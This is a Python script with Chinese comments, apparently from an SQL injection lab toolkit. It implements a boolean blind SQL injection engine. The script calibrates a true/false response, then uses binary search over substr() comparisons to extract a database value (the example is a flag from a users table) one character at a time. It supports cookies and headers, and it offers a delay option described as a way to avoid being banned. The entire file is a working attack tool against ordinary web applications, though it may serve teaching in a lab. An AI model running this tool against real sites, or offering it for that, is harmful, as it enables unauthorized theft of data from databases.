#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
布尔盲注引擎 —— 一个字符一个字符把数据"问"出来
------------------------------------------------------------------
页面只回"对"或"错"，那就只能问是非题：第 1 个字符比 'M' 大吗？
每次问把候选范围砍一半（二分），一个字符 7 次提问，20 字的数据 140 次请求。
本脚本用字符串比较（substr(...) > 'x'）而不是 ascii()，因为 MySQL 和 SQLite
对字符串比较的语义是通用的，而 ASCII 函数各家名字不一样。
"""
import argparse, urllib.parse

LO, HI = 32, 126        # 可打印 ASCII 范围

def build(url, key, orig, payload, comment, quote):
    u = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    qs[key] = [(orig or "1") + quote + " AND " + payload + comment]
    return u._replace(query=urllib.parse.urlencode(qs, doseq=True)).geturl()

class Blind:
    def __init__(self, a, hd):
        self.a, self.hd = a, hd
        self.u = urllib.parse.urlparse(a.url)
        qs = urllib.parse.parse_qs(self.u.query, keep_blank_values=True)
        self.key = a.param or (list(qs)[0] if qs else None)
        if not self.key:
            die("URL 没有参数，用 --param 指定")
        self.orig = a.base or (qs.get(self.key, ["1"])[0] if qs.get(self.key) else "1")
        self.req = 0
        self.text_t = None
        self.text_f = None

    def fire(self, payload):
        self.req += 1
        url = build(self.a.url, self.key, self.orig, payload, self.a.comment, self.a.quote)
        r = http(url, headers=self.hd, timeout=self.a.timeout)
        if self.a.delay:
            __import__("time").sleep(self.a.delay)
        return r

    def calibrate(self):
        """打一次真、一次假，记住两个"标准响应"，之后全靠相似度判真假"""
        rt = self.fire(self.a.true)
        rf = self.fire(self.a.false)
        self.text_t, self.text_f = rt.text or "", rf.text or ""
        d = sim(self.text_t, self.text_f)
        if d > 0.98:
            die("真值和假值的响应几乎一样（相似度 %.3f）。判据不成立，先跑 04_bool/bool_compare.py" % d)
        ok("判据建立：真 %dB / 假 %dB，相似度 %.2f（越低越好）"
           % (rt.length, rf.length, d))

    def ask(self, cond):
        """问一句是非题，cond 是能塞进 WHERE 的条件表达式"""
        r = self.fire(cond)
        st = sim(r.text or "", self.text_t)
        sf = sim(r.text or "", self.text_f)
        return st > sf

    def length_of(self, sql):
        """先求长度：字符太长可以设上限，也能验证取回来的是不是完整"""
        lo, hi = 0, self.a.max
        while lo < hi:
            mid = (lo + hi) // 2
            if self.ask("length(%s) > %d" % (sql, mid)):
                lo = mid + 1
            else:
                hi = mid
        return lo

    def char_at(self, sql, i):
        """第 i 个字符（1 起）。用字符串比较二分，避开了 ascii()/unicode() 的方言差异"""
        lo, hi = LO, HI
        while lo < hi:
            mid = (lo + hi) // 2
            if self.ask("substr(%s,%d,1) > %s" % (sql, i, self.q(chr(mid)))):
                lo = mid + 1
            else:
                hi = mid
        c = chr(lo)
        # 兜底：如果这个字符连"大于空格"都不成立，说明越界了
        if not self.ask("substr(%s,%d,1) >= %s" % (sql, i, self.q(" "))):
            return None
        return c

    def q(self, s):
        """把字符串变成 SQL 字面量，单引号要转义成两个"""
        return "'" + s.replace("'", "''") + "'"

def main():
    ap = argparse.ArgumentParser(
        description="布尔盲注引擎：用二分法逐字符把数据问出来。先跑 bool_compare.py 找判据。",
        epilog="例：python 04_bool/bool_engine.py --url \"http://lab/vuln/bool?id=1\" --param id --quote \"\" --true \"AND 1=1\" --false \"AND 1=2\" --sql \"(SELECT flag FROM users LIMIT 1)\"")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个参数")
    ap.add_argument("--true", default="1=1", help="真值条件，默认 1=1")
    ap.add_argument("--false", default="1=2", help="假值条件，默认 1=2")
    ap.add_argument("--sql", help="要取的值的子查询，例如 (SELECT flag FROM users LIMIT 1)")
    ap.add_argument("--pos", type=int, default=1, help="从第几个字符开始取，默认 1（可用来断点续取）")
    ap.add_argument("--max", type=int, default=120, help="最大长度，默认 120，取到就停")
    ap.add_argument("--len-only", action="store_true", help="只求长度，不取内容")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符")
    ap.add_argument("--base", help="参数原始值")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=10, help="超时秒数")
    ap.add_argument("--delay", type=float, default=0, help="每次请求后休眠秒数，防封，默认 0")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    if not a.sql:
        die("必须给 --sql，例如 --sql \"(SELECT flag FROM users LIMIT 1)\"")

    hd = {}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hd[k.strip()] = v.strip()
    if a.cookie:
        hd["Cookie"] = a.cookie

    b = Blind(a, hd)
    sql = a.sql.strip()
    if not sql.startswith("("):
        sql = "(" + sql + ")"

    info("目标 %s" % a.url)
    info("取值 %s" % sql)
    b.calibrate()

    info("先问长度……")
    n = b.length_of(sql)
    ok("长度 = %d" % n)
    if n <= 0:
        die("长度是 0，说明子查询取回来是空的。检查表名/字段名")
    if a.len_only:
        if a.json:
            json_out({"url": a.url, "sql": sql, "length": n, "requests": b.req})
        return

    end = min(n, a.max)
    start = max(1, a.pos)
    out = []
    info("逐字符提取 %d~%d……" % (start, end))
    for i in range(start, end + 1):
        c = b.char_at(sql, i)
        if c is None:
            warn("第 %d 位取不到，提前收工" % i)
            break
        out.append(c)
        sys.stdout.write("\r    [%3d/%3d] %s" % (i, end, "".join(out)[-40:]))
        sys.stdout.flush()
    print()

    val = "".join(out)
    if a.json:
        json_out({"url": a.url, "sql": sql, "length": n, "value": val,
                  "partial": len(val) < n, "requests": b.req})
        return
    print()
    ok("结果（%d 字符，%d 次请求）：" % (len(val), b.req))
    print()
    print("    " + val)

if __name__ == "__main__":
    main()
